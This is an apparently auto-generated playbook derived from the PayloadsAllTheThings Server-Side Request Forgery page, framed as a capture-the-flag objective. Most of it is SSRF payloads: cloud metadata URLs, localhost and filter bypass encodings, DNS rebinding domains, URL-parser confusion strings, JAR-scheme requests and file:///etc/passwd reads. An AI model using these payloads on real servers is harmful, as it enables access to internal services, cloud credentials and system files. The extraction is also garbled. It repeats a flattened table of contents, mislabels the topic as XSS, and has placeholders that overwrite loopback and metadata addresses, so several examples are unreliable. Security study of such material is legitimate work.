# Server-Side Request Forgery

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-21682EE290D3354F`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Server Side Request Forgery/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Server%20Side%20Request%20Forgery/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology Bypassing Filters Default Targets Bypass Localhost with IPv6 Notation Bypass Localhost with a Domain Redirect Bypass Localhost with CIDR Bypass Using Rare Address Bypass Using an Encoded IP Address Bypass Using Different Encoding Bypassing Using a Redirect Bypass Using DNS Rebinding Bypass Abusing URL Parsing Discrepancy Bypass PHP filter_var() Function Bypass Using JAR Scheme Bypass Using TLD localhost Exploitation via URL Scheme file:// http:// dict:// sftp:// tftp:// ldap:// gopher:// netdoc:// Blind Exploitation Upgrade to XSS Labs References

## Concept

Tools Methodology Bypassing Filters Default Targets Bypass Localhost with IPv6 Notation Bypass Localhost with a Domain Redirect Bypass Localhost with CIDR Bypass Using Rare Address Bypass Using an Encoded IP Address Bypass Using Different Encoding Bypassing Using a Redirect Bypass Using DNS Rebinding Bypass Abusing URL Parsing Discrepancy Bypass PHP filter_var() Function Bypass Using JAR Scheme Bypass Using TLD localhost Exploitation via URL Scheme file:// http:// dict:// sftp:// tftp:// ldap:// gopher:// netdoc:// Blind Exploitation Upgrade to XSS Labs References

## Objective

Reproduce the documented solution for Server-Side Request Forgery and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Methodology
- Methodology (command 2)
- Bypass Localhost with a Domain Redirect
- Bypass Localhost with CIDR

## Tools

burpsuite, python, file, john, docker, nslookup

## Phases

### analysis: Methodology

SSRF is a security vulnerability that occurs when an attacker manipulates a server to make HTTP requests to an unintended location. This happens when the server processes user-provided URLs or IP addresses without proper validation. Common exploitation paths: Accessing Cloud metadata Leaking files on the server Network discovery, port scanning with the SSRF Sending packets to specific services on the network, usually to achieve a Remote Command Execution on another server Example: A server accep

```py
url = input("Enter URL:")
response = requests.get(url)
return response
```

### analysis: Methodology (command 2)

SSRF is a security vulnerability that occurs when an attacker manipulates a server to make HTTP requests to an unintended location. This happens when the server processes user-provided URLs or IP addresses without proper validation. Common exploitation paths: Accessing Cloud metadata Leaking files on the server Network discovery, port scanning with the SSRF Sending packets to specific services on the network, usually to achieve a Remote Command Execution on another server Example: A server accep

```bash
http://{target_ip}/latest/meta-data/
```

### exploitation: Bypass Localhost with a Domain Redirect

The service nip.io is awesome for that, it will convert any ip address as a dns.

```bash
NIP.IO maps ..nip.io to the corresponding , even 127.0.0.1.nip.io maps to 127.0.0.1
```

### exploitation: Bypass Localhost with CIDR

The IP range {target_ip}/8 in IPv4 is reserved for loopback addresses. If you try to use any address in this range ({target_ip}, {target_ip}, etc.) in a network, it will still resolve to the local machine

```bash
http://{target_ip}
http://{target_ip}
http://{target_ip}
```

### exploitation: Bypass Using Rare Address

You can short-hand IP addresses by dropping the zeros

```bash
http://0/
http://127.1
http://127.0.1
```

### exploitation: Bypass Using DNS Rebinding

Create a domain that change between two IPs. 1u.ms - DNS rebinding utility For example to rotate between {target_ip} and 169.254-169.254, use the following domain: Verify the address with nslookup.

```bash
make-{target_ip}-rebind-169.254-169.254-rr.1u.ms
```

### exploitation: Bypass Using DNS Rebinding (command 2)

Create a domain that change between two IPs. 1u.ms - DNS rebinding utility For example to rotate between {target_ip} and 169.254-169.254, use the following domain: Verify the address with nslookup.

```bash
nslookup make-{target_ip}-rebind-169.254-169.254-rr.1u.ms
Name:   make-{target_ip}-rebind-169.254-169.254-rr.1u.ms
Address: {target_ip}

nslookup make-{target_ip}-rebind-169.254-169.254-rr.1u.ms
Name:   make-{target_ip}-rebind-169.254-169.254-rr.1u.ms
Address: {target_ip}
```

### exploitation: Bypass Abusing URL Parsing Discrepancy

A New Era Of SSRF Exploiting URL Parser In Trending Programming Languages - Research from Orange Tsai Parsing behavior by different libraries: http://{target_ip} &@{target_ip}# @{target_ip}/. urllib2 treats {target_ip} as the destination requests and browsers redirect to {target_ip} urllib resolves to {target_ip} Some parsers replace http:127.0.0.1/ to http://127.0.0.1/

```bash
http://{target_ip}:80\@{target_ip}:80/
http://{target_ip}:80\@@{target_ip}:80/
http://{target_ip}:80:\@@{target_ip}:80/
http://{target_ip}:80#\@{target_ip}:80/
http:127.0.0.1/
```

### exploitation: Bypass PHP filter_var() Function

In PHP 7.0.25, filter_var() function with the parameter FILTER_VALIDATE_URL allows URL such as: http://test???test.com 0://evil.com:80;http://google.com:80/

### exploitation: Bypass Using TLD localhost

There was a reserved tld called .localhost, it can accept arbiratry domains and resolves to the localhost ip, here is an example

```bash
ping PayloadsAllTheThings.localhost -c 1
PING PayloadsAllTheThings.localhost (::1) 56 data bytes
64 bytes from ip6-localhost (::1): icmp_seq=1 ttl=64 time=0.070 ms

--- PayloadsAllTheThings.localhost ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.070/0.070/0.070/0.000 ms
```

### exploitation: Bypass Using JAR Scheme

This attack technique is fully blind, you won't see the result.

```bash
jar:scheme://domain/path!/
jar:http://127.0.0.1!/
jar:https://127.0.0.1!/
jar:ftp://127.0.0.1!/
```

### analysis: File

Allows an attacker to fetch the content of a file on the server. Transforming the SSRF into a file read.

```bash
file:///etc/passwd
file://\/\/etc/passwd
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Server Side Request Forgery/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Server%20Side%20Request%20Forgery/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
